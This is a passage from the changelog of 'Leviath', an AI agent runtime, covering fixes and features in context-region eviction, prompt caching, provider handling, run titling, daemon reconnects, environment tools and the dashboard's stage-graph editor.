  described as though it did. The pointer promised the full result whatever the
  region had actually kept, so a full region silently turned a fetched source
  into `[result omitted]` while the model went on reasoning as if it were there
  - three of thirty-five entries in one run, two of them dropped outright.
- Fixed: `admission = "evict"` evicts. It is the default and has always been
  documented as "make room for the write - roll off the oldest entry", but a
  write that did not fit was refused exactly as under `admission = "reject"`;
  only a sliding window's *count* limit ever dropped anything. A working region
  now rolls its oldest entries off to admit a new write, which is what stops the
  newest material being the thing that gets lost. Regions that own their own
  retention are untouched: `pinned` and persistent custom regions are meant to
  survive the run, a `hashmap` already evicts by LRU, and a custom region's
  `on_overflow` script is the author's policy and is not overridden. An entry
  larger than the whole region still fails without emptying it, since evicting
  for it would destroy what is held and fail anyway.
- Fixed: region budgets scale with the model again. Every bundled region paired
  `budget = "N%"` with an absolute `max_tokens`, and the cap is the smaller of
  the two above roughly a 167k window - `researcher` ran on a 1,048,576-token
  model with `raw_findings` asking for 30%, or 314,573 tokens, and getting
  40,000. Resolving each bundled layout at 200k and at 1M produced almost
  identical numbers, a growth of 1.03x across a 5.24x difference in window. The
  guard-rails are gone, along with the `threshold_tokens` that independently
  capped compaction triggers, so the percentage decides. `lev create`'s
  templates and the blueprint editor's new-region defaults lose their caps too,
  and the editor can now see and set `min_tokens`, which it never modelled.

- New: the scripts API manages Rhai model providers. `provider` joins `tool`,
  `region_hook`, `stage_hook` and `output_validator` as a `kind` on
  `GET /api/scripts`, `GET/PUT/DELETE /api/scripts/{kind}/{name}` and
  `POST /api/scripts/validate`, so a console can list, open, edit, validate and
  save the drop-in providers in `~/.leviath/providers` instead of leaving them
  as the one extension point that needed a text editor on the host. A provider
  belongs to the machine rather than to an agent, so it is listed either way and
  the routes refuse an `?agent=` rather than quietly scoping themselves to a
  directory nothing loads. Each entry carries what the script's `// @` comments
  declare, so a listing can show a provider's description and default model
  without fetching every file. Announced as `scripts.providers`; the API
  contract version is now 0.4.0.
- Fixed: a run is never titled with the model's own thinking. Runs on a
  reasoning model were coming back titled "We need to generate a short title
  for the user's request. The user wants to buil", which is chain-of-thought
  cut at exactly the 80-byte display cap. Three things lined up. The titling
  call allowed 64 output tokens, and a reasoning model spends that working up
  to an answer it then never reaches. The OpenAI-shaped parsers promote the
  `reasoning` channel into the reply when the reply itself is empty, which is
  right for an agent turn and wrong for this one. And the sanitizer, finding no
  line short enough to be a title, fell back to the first line truncated, so
  the prose was stored rather than discarded. Now the title call asks the
  provider not to think in the spelling that provider understands (`think` for
  Ollama, `reasoning` for OpenRouter), has 512 tokens in case it thinks anyway,
  and refuses both a reply that stopped at the token limit and one with no line
  that fits. A run with no title shows the task you typed, which is what the
  dashboard and `lev ps` already did. The cap is also measured in bytes on both
  sides now, so an 80-character CJK title is refused rather than sliced a
  quarter of the way through, and `<thinking>` and `<reasoning>` are stripped
  alongside `<think>` for local models that write the tags inline.
- Fixed: a provider script that defines `initialize` but not `inference` is
  refused when it loads, rather than compiling, initializing, caching, and then
  failing at the first inference part-way into a run. It is now skipped with a
  warning like any other broken script, so model selection falls through to the
  next configured model, and `POST /api/scripts/validate` reports it before the
  file is even saved. Validation still runs nothing: the entry points are read
  off the compiled script, never called.
- Fixed: a `[model_providers.<name>]` entry no longer prints its credentials
  through `Debug`. Both the `api_key` and the extra keys forwarded into the
  script's `initialize` were printable, where the first-party provider config
  had been careful not to be; the two now agree, reporting whether the key is
  set and the names in the extra table and nothing more.
- New: `lev dash` has an Agents screen (`a`): the catalog of agents this
  machine can run, with each one's graph, and an editor that builds one on
  the same canvas the explorer draws. Stages are boxes you add (`a`),
  connect (`c`, or drag a handle), select and delete; an inspector edits
  whatever is selected: the agent's description, entry stage, default
  model and shared context regions; a stage's behaviour (mode, description,
  tries, revisits, allow-complete, fan-out settings, its loop back to
  itself), its model chain and tools (the models every configured provider
  reports, on top of the built-in catalog; the tools this install has), and
  its context (the regions it sees, a layout of its own or the shared one,
  where tool results land, per-tool routing); a path's kind, hint, approval
  gate and what context crosses it (everything, pinned only, summarized, or
  per-region rules with the summary instructions); a context region's every
  setting. Prompts open full screen, and `Ctrl-E` hands one to `$EDITOR`
  and takes it back. Every edit is checked as `lev validate` would check
  the file, with the problems on a line under the graph and a `!` on the
  stage they name; saving is refused while there are errors. Undo and redo,
  a view of the exact file that will be saved, and arrangements kept per
  agent. New agents start from a two-stage starter or as a copy of any
  agent in the catalog; a bundled agent opens from its embedded copy and
  installs when saved, scripts and all; an edited bundled agent can be
  reset to the bundle. The editor keeps a file's comments, order and
  formatting: it edits the manifest as a document. The canvas has a
  right-click menu for the stage, path or empty canvas under the pointer,
  a click on empty canvas selects nothing, undo and redo are `Ctrl-Z` and
  `Ctrl-Y`, and every bar names its controls: the run list calls the
  screen out next to "new run". `r` on the catalog renames an installed
  agent (directory, manifest name and saved arrangement together); reset
  to the bundled copy moved to `R`.
- **Breaking (websocket):** stage transitions and tool calls are frames of
  their own. `stage_transition`, `tool_call_started` and `tool_call_finished`
  used to arrive wrapped as `{"type":"world","event":{...}}`, so a client had
  to know to unwrap them and per-run filtering read the run id out of untyped
  JSON. They are flat, typed frames now and the `world` envelope is gone. The
  API version moves to `0.4.0` and `GET /api/config` announces
  `events.stage_and_tool`.
- Changed: `agent_spawned` says who spawned a sub-agent. `parent_id` was
  always `null`, because the underlying world event carried no parent, so a
  console rendering a run tree had to fetch every new run to find out where it
  hung; a fan-out of thirty workers was thirty fetches for a fact the spawn
  already knew. Announced as `events.spawn_parent`.
- Fixed: a run spawned through `POST /api/agents` arrived on the websocket
  twice. The route sent its own `agent_spawned` on top of the one the daemon
  already emits for every run, so a console counted the run twice, and only
  for the runs that came in over HTTP.
- Added: one test drives a real run from the host's change-detection pass,
  over a real control socket, through the event relay, to a real websocket
  frame. Each link had a test and none of them joined, so a break at any seam
  between them passed the whole suite.
- Fixed: `lev serve`, `lev dash`, and `lev agent-client` ride out a daemon
  restart instead of breaking. A request that lands while the daemon is down
  (a `lev daemon restart`, a supervisor relaunch, or the restart that follows
  `lev update`) waits up to ten seconds for it to come back and is served by
  the new daemon, where before `lev serve` answered 503 and the ACP bridge
  refused the turn, for a daemon that was back a second later. The wait is per
  outage, not per request: a daemon that is really gone costs one caller the
  ten seconds and every caller after that fails fast until it returns. Only
  requests that cannot double an effect are retried after they were sent; a
  spawn or a message that got no reply is reported rather than sent twice. The
  ACP bridge follows a run onto the new daemon mid-turn instead of ending the
  turn with a truncated reply. One-shot commands (`lev ps`, `lev cancel`) are
  unchanged: a daemon that is not running is still reported at once.
- New: the daemon says who it is (version, build, pid) in the control
  handshake, and each front-end uses that to tell a restart from an update.
  `lev serve` logs the reconnect, tells WebSocket subscribers with a
  `daemon_link` event (connected or not, which daemon, whether it restarted),
  and when the daemon came back on a different build than the server, says so
  in the log, in the event, and in a `daemon_link` greeting to every new
  WebSocket subscriber, with the remedy: restart `lev serve`. Requests keep
  working while the two still understand each other; one that fails because
  they no longer do answers 502 with the same text instead of a 503 that a
  daemon restart cannot fix. `lev dash` says the same in its log and a toast,
  and wears a chip on the run list while the daemon is unreachable or
  updated. The ACP bridge tells the editor in the conversation.
- New: six read-only environment tools, so an agent can ground itself in the
  world it is actually running in. `current_time` reports the date and time in
  UTC and local with the timezone and offset; `system_info` the operating
  system, version, architecture, CPU count, hostname and free disk;
  `locale_info` the user's language and region; `environment_info` the working
  directory, the well-known directories, `PATH` and the environment variables
  the agent may see; `which_command` whether a program is installed and where;
  and `runtime_info` this run's own agent, stage, iteration, model, context use
  and whether anyone is available to answer a question. All six default to
  `allow` and take no action. This closes a real gap: a research agent with no
  way to ask the date reasoned from its training cutoff and worked a stale news
  cycle.
- New: a region can seed itself from tool calls -
  `seed = { tools = ["current_time", "system_info"] }` - so an agent's first
  inference already carries what those tools would have said. Several calls fill
  one region, each under a heading naming the tool. Any tool the agent could
  call works: a built-in, an MCP server's, or a Rhai script's. Each call
  resolves against the same `[tool_permissions]` the tool lane applies mid-run,
  so a seed reaches nothing the agent could not, and a tool set to `ask` is
  refused rather than prompted because a seed runs before any prompt exists.
  `lev validate` lists them as `tool-seed`.
- New: `refresh = "each_stage"` on a tool seed re-runs its calls whenever a
  stage is entered, for a seeded region whose answer moves. The stage waits for
  the refreshed region before its first request, so the values are in place for
  the turn that reads them; a failed call leaves the region as it was rather
  than blanking it. The default stays `once`, which is what every other seed
  kind does.
- Fixed: `deep-researcher`, `researcher` and `wide-researcher` now know what day
  it is. Each seeds a pinned `environment` region from `current_time` and
  `locale_info`, and their research stages are told to judge "recent", "current"
  and "latest" against it rather than against whatever they remember. This is
  the bug that prompted the tools above: with no way to ask the date, a research
  run reasoned from its training cutoff and worked a stale news cycle.
- Fixed: `environment_info` reports credential-shaped environment variables by
  name with the value withheld, through the same `[security] allow_env_vars`
  gate a Rhai `env_var` read answers to, so an agent can tell a key is set
  without being handed it.

- New: `lev dash` draws a run's blueprint as a stage graph. The stage
  explorer (`g` in the detail view) is a canvas now: stages are boxes on
  layers, transitions are routed edges, the stage the run is in spins in
  the run's colour, the last transition it took is animated, revisit loops
  run along a lane below the boxes, and the escape edges (`error`,
  `dead_end`, `stuck`, `max_iterations`) hide behind `e` because nearly
  every stage has one to the same hub. Arrows select a stage, `Enter` opens
  its tab, `+`/`-` zoom, `f` fits, and the mouse pans, zooms and clicks.
  Every run has a graph (a linear blueprint is a chain); before, a linear
  run got a toast saying there was nothing to explore. The picture comes
  from the new `rataflow` canvas crate, built without its own layout: the
  layered layout the explorer already had places the boxes.
- New: `lev validate --graph` prints the same stage graph as plain text
  (`--width` caps how wide).
- New: the detail view's stage row is the blueprint's graph on a terminal
  at least 36 rows tall, drawn by the explorer's canvas: the same boxes,
  edges and colours, the stage the run is in lit up, the selected box the
  open stage tab. `←`/`→` walk the graph, `1`-`9` jump by number, a click
  picks a box, and boxes drag. The flat strip stays on shorter terminals.
- New: the new-run screen previews the selected blueprint's stage graph
  above the task, bundled blueprints included before they are installed,
  and says so when a manifest cannot be read.
- Changed: the stage graph never shrinks its boxes to fit. The layers run
  left to right when that fits and top to bottom when only that does (`r`
  turns it by hand); when neither fits the canvas starts at the entry stage
  and pans, with a minimap once there is more graph than screen. Boxes keep
  their frame at every size and cut the name before anything else, the
  selected one gets a thick bright frame rather than reversed text, edge
  animation runs at a walking pace, a dotted grid sits under the graph, and
  boxes can be dragged into an arrangement of your own, which the explorer
  keeps for the run.
- Changed: while a run is on the canvas the graph draws only the path and
  the options: the stages the run has been through and is in, the
  transitions between them, and what it can do from here with the stages
  that leads to. A stage no line reaches is not drawn either; `t` shows the
  whole graph. Hint bars fit the terminal: what does not fit gives way from
  the end (the explorer's) or the middle (the dashboard's, keeping help and
  back), with an ellipsis where it went, and the graph pane's title
  shortens on a narrow pane.
- Fixed: shortcuts that worked but were never hinted or documented. The
  detail view's hint bar names `g` (the graph) and `1-9`; the main list's
  names `m` (MCP servers); the log panel's names PgUp/PgDn, `?` and the
  `g`/`G` aliases; the response pane's names PgUp/PgDn; the setup wizard's
  footer names `?`, Ctrl-S and Ctrl-R on every step. The help overlays
  mention Shift-Tab where it works, and say where `?` types text and F1 is
  the way in. The dashboard docs gained the log panel and MCP screen key
  tables and the keys the detail view, new-run screen and response pane
  were missing.
- Fixed: `default_model` written as `provider/model` next to the provider it
  names, such as `default_model = "ollama/qwen3.8:latest"` under
  `default_provider = "ollama"`, was sent to the provider verbatim, and Ollama
  answered `model 'ollama/qwen3.8:latest' not found`. The setting is a bare
  model id, but `--model` and `fallback_order` take the qualified form and an
  OpenRouter id already has a slash in it, so the qualified form kept getting
  written. The resolver now drops a leading `<default_provider>/`, config load
  and `lev doctor` say what the setting was read as, and the docs say which
  form each setting takes. OpenRouter's own `openrouter/auto`-style ids are
  left alone.
- Fixed: `default_model` lost to the blueprint's own entry on the same
  provider. Every bundled agent lists Ollama as `qwen3.5:9b`, so
  `default_provider = "ollama"` with `default_model = "qwen3.8:latest"` still
  ran on `qwen3.5:9b`, a model the user may never have pulled. The user's
  default now leads on its provider, with the blueprint's entries behind it as
  the failover, which is the order the docs already described.
- Fixed: a daemon restart pinned every stage of a reloaded run to the model
  its entry stage had resolved to. The reload rebuilt the run's spawn
  arguments with `meta.json`'s `model` label (always set once a run has
  started) as if it were the `--model` override, so a run launched with no
  override came back with its failover list gone, and one whose provider had
  been removed since could not reload at all. `meta.json` now records the
  override actually given at launch (`model_override`), and the reload
  replays that, resolving each stage afresh when there was none. Runs written
  before this field reload with no override.
- Changed: a fan-out stage's `max_workers` defaults to 30 rather than 4, so
  a split that produces ten work items runs them at once instead of in
  waves. `max_workers = 0` now means unlimited, where it used to be read
  as 1, and `max_items = 0` is spelled out as no ceiling. The daemon's
  inference pool still paces the requests, so a wide fan-out queues at the
  model rather than at the stage. The bundled `reviewer`, `data-analyst`,
  `deep-researcher`, `log-analyzer` and `wide-researcher` agents raise both
  caps to 30. A negative or non-numeric cap is a validation error; before,
  `max_workers = -1` ran unbounded and `max_items = "twelve"` ran uncapped.
- New: `GET /api/blueprints/{name}` carries `fan_outs`, one entry per
  fan-out stage with its worker source, merge stage and both caps resolved
  as the daemon applies them (`null` for unlimited). Announced as
  `blueprints.fan_outs` in the `capabilities` list on `GET /api/config`.
  Until now the only limit a console showed for a fan-out stage was
  `max_iterations`, so the caps that decide how many workers a stage gets
  looked like a retry count.

## 0.4.0 - 2026-08-18

- New: a provider can be reached through a gateway, with
  `[providers] <provider>_base_url` for `anthropic`, `openai`, `google` and
  `openrouter` (env fallbacks `ANTHROPIC_BASE_URL` and friends, so a machine
  behind one needs no config file). For an enterprise gateway or a self-hosted
  proxy that speaks the same API on another origin. One setting per provider
  rather than one covering all of them, because a gateway usually fronts one
  family and pointing the rest at it would break them. Unset means the vendor's
  own endpoint, so nothing changes for a config that says nothing. A gateway
  serving model IDs the vendor never published describes them in
  `[model_capabilities.<id>]`, which already worked; what was missing was any
  way for configuration to reach the host.

- Fixed: two provider 400s the runtime built for itself at a tight context
  window. A prompt that reached the window left a completion budget of zero, and
  the request went out with it - which OpenAI rejects as
  `Invalid 'max_completion_tokens': integer below minimum value` and Anthropic
  likewise. The budget now has a floor of one, and stays capped at what the
  window has left, because a provider rejects prompt-plus-completion past the
  window just as readily; a prompt that leaves no room to answer says so in the
  log rather than only in a 400. Separately, a compaction that returned an empty
  summary had that blank stored in place of the region it summarized, and it
  later reached a provider as a zero-length turn, which is
  `user messages must have non-empty content`. An empty summary now leaves the
  region as written, and no message with nothing in it is sent at all. Neither
  400 reads as transient, so both were retried until the run died.

- Changed: a `temporary` or `clearable` region declared `volatility = "grows"`
  is now split and cached like any other growing region. Both kinds say when the
  region is thrown away - one at stage exit, the other on demand - and nothing
  about whether the contents hold still in between, but both were tagged
  uncacheable on the strength of that name. Right at the boundary, wrong
  everywhere else: a stage that reads a corpus into a `temporary` region and
  then works through it for forty calls re-sent the whole corpus at full rate on
  every one of them, which measured as 5.36M tokens across 46 calls and the
  largest single cost line in that run. A region that declares nothing keeps
  exactly the behaviour it had, so this only reaches a blueprint that asked for
  it.

- Fixed: the live conversation always ends the request. A custom region is the
  only kind whose `render` hook can emit conversation messages, and it emitted
  them at whatever position its author declared the region - so one declared
  after the conversation put its contents *behind* the last user turn. A model
  reads the end of its input as "now", and for an agent that is the dialogue it
  is having; with a document corpus in that region, what sat in the position the
  model weighs most heavily was a wall of reference material and the agent
  stopped behaving like it was in a conversation. Emitted messages now render in
  front of the conversation wherever the region sits, which leaves a blueprint
  that already declared it earlier completely unchanged.

- Fixed: the context window corrects its own token estimate against what the
  provider reports charging, so a run on a hard context window evicts in time
  instead of overflowing it. Everything is sized with bytes-over-four, which on
  dense ASCII - code, mostly - reads about 10% light. A 27B model pinned to
  `num_ctx 32768` therefore assembled 32,497 real tokens while believing it was
  inside its budgets: the 0.9 eviction trigger was meant to leave 3,277 tokens
  of margin and was really leaving 269, less than one tool result, so the next
  read overflowed the window. Every response already reports `prompt_tokens`
  from the server's own tokenizer, and the runtime now records what it believed
  each request would cost and adds the measured difference to its accounting.
  The correction is additive rather than a ratio, because most of what separates
  the two figures is overhead the window never sees - tool schemas, hint blocks,
  provider framing - and that costs the same whether a region holds ten tokens
  or ten thousand. It only ever tightens and only on measured evidence: a
  provider charging less than estimated, which is every provider on text with
  any non-ASCII in it, changes nothing.
- Fixed: Ollama's `no user query found in messages` is reported as the size
  error it is, when the request that provoked it did carry a user turn. Ollama
  does not refuse an oversized request, it truncates from the front, and when
  the last user turn is what falls off it then reports the conversation's shape
  rather than its size - which sent two separate investigations after
  message-shape bugs. Since a `500` reads as transient it was also retried on
  backoff, and every attempt sent the same oversized conversation.

- Breaking: every MCP tool is named `<server>__<tool>`, whether or not anything
  would have collided. A tool used to be advertised bare and prefixed only on a
  clash, which made the name a function of registration order: registration
  follows `config.toml`, so two servers both offering `search` gave the bare
  name to whichever was listed first. `available_tools = ["search"]` therefore
  meant a different server's tool depending on the order of a file the blueprint
  does not control. A blueprint naming a bare MCP tool stops matching, though a
  name that resolves to exactly one server is now rewritten for you rather than
  silently dropped. No bundled agent is affected; none of the seven names an MCP
  tool. The separator is `__` and not the `.` it reads better as, because the
  advertised name goes to the model provider, which accepts only
  `[A-Za-z0-9_-]` and rejects the whole request otherwise.
- Breaking: the run archive's version number marks a change to its *framing* -
  the preamble, the length prefix, the payload encoding - and an archive newer
  than the build reading it is refused by name. It was read by every caller and
  compared by none, so a future format change would have been parsed as the
  current one and produced nonsense from whatever the length prefixes said.
- Fixed: a reader steps over a record kind it does not know instead of stopping
  at it. Records are length-prefixed and nothing used that, so a frame whose
  contents a build could not parse was treated like a frame whose end it could
  not find: the read stopped there and returned the prefix. That made adding a
  record kind a breaking change, and it was already live - `InferenceUsage`
  shipped in 0.3.10 and is written on every provider call, so an older
  `leviath-core` read a 0.3.10 journal as "header, then nothing". Adding a
  record kind no longer moves the version, because older builds can now read
  past it.
- Fixed: a provider gets one system message however many blocks were assembled.
  Leviath models system content as blocks, one per pinned region, and the OpenAI
  chat shape has no such concept - it has *a* system message. The shared builder
  emitted one per block, which permissive servers tolerate and strict ones do
  not: Ollama with a Qwen 3.x template answers `HTTP 500 {"error":"system
  message must be at the beginning"}`, which is a misleading way to say "at most
  one". Every multi-region blueprint, which is every real agent, failed on its
  first inference against those models. Anthropic has its own builder, where
  block structure earns its keep through per-block `cache_control`, and is
  unchanged.
- Fixed: a resumed run is not re-titled. `PendingTitle` was attached on every
  build with no fresh-versus-reload check, so each pause and resume bought
  another titling call.
- Fixed: an unattended run parks rather than failing when the fix is somebody
  else's. A benchmark round crossed an empty account mid-tier and lost 31 runs
  across three terminal shapes, none resumable, all one cause. `paused` is
  visible in `meta.json` and `lev ps --json`, so a harness that can top up an
  account and `lev resume` gets the work back, and one that cannot cancels the
  run for the cost of a second. A credits failure on an output stage also used
  to route through the transition logic and report "never called
  submit_output", naming the wrong cause to everything downstream.
- New: a stage can grant a whole MCP server with
  `available_connectors = ["github"]`, resolved at spawn against what that
  server actually advertises and merged with `available_tools`. Naming tools one
  by one meant knowing a list that is not the blueprint author's to know - it is
  whatever the server advertises today - so a tool added later was never
  offered, with nothing said.
- New: `DELETE /api/runs/{id}` removes a finished run's record, and
  `DELETE /api/runs?before=<unix>` or `?ids=` prunes many at once. Cancelling and
  deleting are different verbs: `DELETE /api/agents/{id}` stops the work and
  keeps the record. A console could list runs, read them, cancel them and never
  get rid of one. A live run is refused with 409, an already-deleted one answers
  404 so a repeat is readable, and a run whose record will not parse needs
  `?force=true` - an unreadable record is what a live run looks like to a build
  whose `RunMeta` has moved on. Announced as `runs.delete` and
  `runs.delete.bulk`.
- New: regions that assemble into the system prompt carry their own name above
  their contents. An agent writes to a region *by name* and the prompt showed it
  every region's contents with nothing saying which region they came from, so it
  could read `sources_index`, write to `sources_index`, and have no way to know
  they were the same place. Three tokens per region, however many entries it
  holds.
- New: a region takes a `description`, and `describe_in_prompt = true` shows it
  to the model as well. On its own it is documentation and costs nothing:
  `lev dash` prints it under the region, `GET /api/blueprints/{name}` returns it
  with the region's kind and budget, and `context.json` carries it so no reader
  has to re-parse the manifest to explain a region it is already showing.
- New: an Ollama stage can turn off a reasoning model's thinking with
  `think = false` under `[stages.<name>.model.parameters]`. Ollama puts `think`
  at the top level of the request while everything in `parameters` is merged
  into `options`, so setting it there was accepted and ignored. Thinking is
  billed to the same output budget as the answer: asked for a run title in 64
  tokens, qwen3.8 returns an empty string, having spent all 64 deciding what a
  title is.
- Fixed: Anthropic cache markers are anchored to a fixed stride counted from the
  start of the conversation, so a marker stays where the previous request left
  its entry. They used to be placed relative to the newest message, which moves
  every turn by however much that turn appended. Anthropic's lookup only scans a
  bounded run of content blocks back from a marker, so a workload appending a
  dozen blocks a turn - a stage doing parallel reads, say - stepped past that
  window within a few turns and then never got back inside it, rewriting the
  whole conversation at the premium rate from there on. The reads climbed while
  the step stayed under about 20 blocks and stopped at 25, which is what
  identified the bound. The system blocks now claim at most two of the four
  markers, leaving two for the conversation.
- Changed: the bundled agents declare how much each of their regions moves, so
  the prompt-cache ordering applies to them rather than shipping switched off.
  43 regions across the seven: a task, a query or a seeded convention file is
  `stable`; a bibliography, a routed tool result or a compaction history is
  `grows`. Anything revised in place, like the coder's plan, keeps the
  pessimistic default. Measured on `log-analyzer`, the manifest the only
  difference: the cache hit rate went from 20.5% to 30.7% and the cost per
  iteration fell about 7% - prompt caching compounds with run length and region
  size, so a short run shows a fraction of what a long one does.
- Fixed: Anthropic cache markers are placed in front of a region that changes,
  rather than after it, and more than one of the four is used. They were grouped
  by a hint derived from the region's kind, so a prompt of several pinned
  regions was one group and got a single marker at its end - past whatever
  churned. Since the marker caches everything before it, that entry could never
  be read and the whole prompt was written at the premium rate every call. The
  API stores up to four prefixes and reads back the longest that still matches,
  so spreading them costs nothing and catches the case where the newest content
  moved. Measured on a 24-iteration run: the cache hit rate rose from 66.5% to
  84.3% and the cost per iteration fell a further 37%.
- New: a region declares how much its contents move, with
  `volatility = "stable" | "grows" | "rewritten"`, and the prompt is ordered by
  it - stable content first, churn last. A provider caches by prefix, so one
  region that changes invalidates the cache for every region behind it, which
  makes the ordering worth money. It could not be inferred: a `pinned` region
  sounds immutable and is written constantly, since `context_write` into a
  findings region is an ordinary move and tool routing sends read results
  straight into one. Measured on a run whose churn was declared first, 24
  iterations either way: the cache hit rate went from 0% to 66.5% and the cost
  per iteration fell 58%. A region that grows is also split so its settled part
  caches while only the newest entries are re-sent. The default is `rewritten`,
  the pessimistic value, so an undeclared blueprint is never made worse -
  declaring is what makes it faster. A region that claims to be `stable` and
  then keeps changing is reported in the log rather than silently paid for.
- Fixed: a cache breakpoint is not placed on a prefix too short for the provider
  to store. Anthropic caches nothing below about 1,024 tokens, and a dumped
  request showed one of the four breakpoints sitting on a 269-byte block, where
  it could never be read back.
- Changed: a cache breakpoint is placed at the end of its tier again, rather
  than being withheld when the content in front of it changed. Withholding it
  also prevents the *read* that would have paid for it, since nothing gets
  stored to match against once the content settles, and it judged staleness
  against the previous request alone while a provider's cache lives for minutes.
  Region ordering now keeps churn out of the prefix at its source, which is the
  part that was measured to help.
- Fixed: a growing context region is no longer rewritten into the prompt cache
  on every call. A region became a single system block, and a provider matches a
  cached prefix only at a block boundary - so the one boundary a region offered
  sat after its newest content, and the moment the region grew the entry named
  there could never be read again. Measured against Sonnet on a twelve-call run:
  456,860 cache-write tokens and zero reads. Regions whose entries append are
  now split into chunks at boundaries that survive into the next request, and a
  breakpoint is only placed where every byte ahead of it is unchanged, so the
  settled history caches and only the tail is re-sent. The same run now writes
  74,256 and reads 300,588, with the per-call write flat rather than ratcheting.
  Runs whose history already lived in the messages are unaffected, to the token.
- Fixed: an Ollama model's context window is read from the server rather than
  guessed from its name. The compiled table matches on a family substring, so
  `qwen3.8-32k` took the `qwen3` arm and was handed 131072 against the 32768 it
  is actually served at. Percentage region budgets resolved against the larger
  number and never evicted, the request overflowed, and Ollama front-truncated
  it and then answered `no user query found in messages` - naming neither the
  size nor the truncation. The daemon now asks each installed model for its
  `num_ctx` at start-up, and says so once per model when a window still had to
  be guessed. Note that the window is the Modelfile's `num_ctx`, not the
  architecture ceiling in `model_info`, which on that model is 262144.
- Fixed: an Ollama tool call gets an id unique to the conversation rather than
  its index within one response. Every turn's first call was `ollama_0`, so a
  window ten turns deep held ten distinct calls nothing could tell apart - and
  the guard that removes a call or response left stranded by eviction pairs them
  by id, so with every id equal it never removed anything for that provider. A
  stranded response then survived at the head of the conversation, which is what
  produced a request with no user query in it.
- Fixed: every request to an OpenAI-dialect server carries a user turn. The task
  lives in a pinned region, so it assembles into the system prompt and a
  conversation can legitimately hold no user message: Ollama with a Qwen 3.x
  template answers `HTTP 500 {"error":"no user query found in messages"}` for
  any request without one. Most shapes were already covered, by the "Begin."
  fallback and by the turn ordering fix; the guarantee now holds for the rest.

## 0.3.10 - 2026-08-14

- Fixed: a run now reports what it was actually billed. A run makes four kinds
  of provider call - stage turns, region compaction, the call that names the
  run, and the call that picks the next stage - and only the first was counted.
  The other three dropped their token usage where their results were collected,
  because each of those channels carried only the summary, title or stage name
  its collector wanted. Measured against a provider serving known amounts, a
  two-stage run with one compacting edge billed 12,000 prompt tokens and
  reported 4,000. Runs that compact, title or branch will now report more than
  they did, because they were always billed more than they reported.
- Added: `run.lvr` records what each provider call cost, as it lands. The
  cumulative counters on progress records mean two calls between two ticks
  arrive downstream as their sum, so a chart of them shows a spike no single
  call ever made - the reported case being a run pinned to a 32k window
  appearing to make a 56k request. Each record names which kind of call it was,
  so "this run cost double what its stages did because its edges compact" is
  now answerable, and "no request ever exceeded the window" is provable from
  the journal instead of inferred from region sizes.
- Added: an agent can release a context entry it has finished with, rather than
  waiting for something to be evicted. A stage that fetches a source, takes the
  three paragraphs that matter and writes them somewhere curated has no further
  use for the raw text - but the runtime only knows sizes, so the raw text sat
  there until pressure happened to push it out. `context_delete` now names an
  entry by key, by position, or as the oldest few, and `context_list` numbers
  its entries so there is something to name.
- Fixed: a key given to `context_append` or `context_write` is honoured on every
  kind of region. It was only ever stored on key-value regions; everywhere else
  the argument was accepted and discarded, so an agent could name an entry, see
  a success message, and then be told that entry did not exist when it tried to
  release it.
- Added: `admission = "reject"` on a region refuses a write that does not fit,
  instead of dropping whichever entry happened to be oldest. Silently evicting
  is a decision about what matters, taken by whichever write arrived when the
  region was full, and the agent never learned it happened. A region set this
  way is also exempt from the window-wide eviction cascade, or the setting would
  only change which part of the runtime did the dropping. The default is
  unchanged.
- Fixed: Anthropic runs stop paying to cache a prefix that already changed.
  Caching works by prefix, so when a mutable region changed since the previous
  request the cache entry is invalidated before it can ever be read - and the
  write premium is charged anyway. One measured run bought 3.3M cache-write
  tokens against 267k reads. The cache breakpoint is now skipped while the
  prefix is moving and re-armed as soon as it settles, so a steady-state run
  keeps the caching it always had.
- Fixed: a stage's instructions get their own region even when the blueprint
  does not declare one. Without it the prompt went to whichever pinned region
  came first, usually the one holding the caller's task - sized for a sentence,
  not for a stage's instructions - and a small window turned that into a spawn
  failure that read as the caller's fault.
- Added: `lev validate` warns when a region designed to evict is bounded by a
  percentage. Eviction only runs at the bound, so the bound is the discipline,
  and a percentage re-reads it every time somebody runs a bigger model: `38%`
  written against a 200k window becomes a 380k ceiling that oldest-first
  eviction never reaches, and the region hoards instead. The warning names the
  resolved number, since that is the part worth acting on.
- Fixed: a run can no longer finish by submitting the name of one of its own
  stages as its answer. A run that dead-ended into its output stage submitted
  the literal string `analyze` and reported `complete`, which reads as success
  to every consumer there is. The submission is handed back to the model to
  answer again rather than failing the run outright.

## 0.3.9 - 2026-08-14

- Added: a parked run says what it is parked on. `WaitingInput` covered four
  different situations - a question for a person, tool calls held for
  approval, a parent held by its own fan-out, and a parent held for
  sub-agents - and only the first two are anybody's to act on, so a parent
  whose children were still working showed as "needs you" in every client.
  `meta.json` now carries `waiting_on`, `lev ps` and the dashboard print it
  in place of the bare status word, and only a run somebody can actually
  unblock wears the warning colour. The field is skipped when absent, so a
  run that is not parked writes the file it always wrote.
- Added: the same reason rides the websocket. A subscriber watching live had
  to fetch the run to find out whether `waiting` meant "go and answer
  something" or "its workers are still going". `agent_status` now carries
  it, and because the reason is part of the change key, a parent whose
  outstanding-worker count falls sends a fresh event instead of leaving a
  subscriber on a stale count.
- Changed: a run whose provider is not configured, whose key was rejected,
  whose key lacks access, or whose account is empty now parks instead of
  failing. Every one of those is deterministic, outside the run's control,
  and undone by one edit somewhere else, so ending the run threw away
  everything it had done to punish somebody for a typo. It parks with its
  retry still staged and `lev resume` picks it up once the machine is fixed.
  The pause is typed rather than a sentence, since a missing provider and an
  empty account are different screens to send somebody to. Unattended runs
  still fail, because a scheduler watching for a terminal status would wait
  for ever for one that never came.
- Fixed: `lev update` refreshes its package index before upgrading, so a
  version published minutes earlier is found instead of requiring a manual
  `brew update` first. Alpha and beta are handled alongside stable.
- Fixed: the reason a run was parked survives a daemon restart. The marker
  lived only in the world, so a reloaded run came back as a bare `Paused` and
  the next persist tick wrote null over the recorded reason - and nothing
  would have recomputed it, because a paused run is never dispatched again.
- Fixed: every code stage has a local model it can actually reach. `coder`
  and `reviewer` named `devstral:24b` as their only ollama candidate, so
  somebody running locally with `qwen3.5:9b` - what every other stage asks
  for - had six stages fall through the whole candidate list and find
  nothing. The specialist is still tried first.
- Changed: one local model across every bundled blueprint. The ollama entry
  was the only one that switched model family between tiers, so a local run
  needed two unrelated pulls to use one agent. Standardised on `qwen3.5:9b`,
  already 31 of the 37 entries.
- Added: `GET /api/tools` lists what an agent on this machine can actually
  use, with each tool's source, so a console no longer ships a hardcoded
  list that omits the tools you wrote and offers ones that do not exist. It
  reports the scripts that failed to compile too.
- Added: `/api/scripts` reads and writes script files by kind, scoped to an
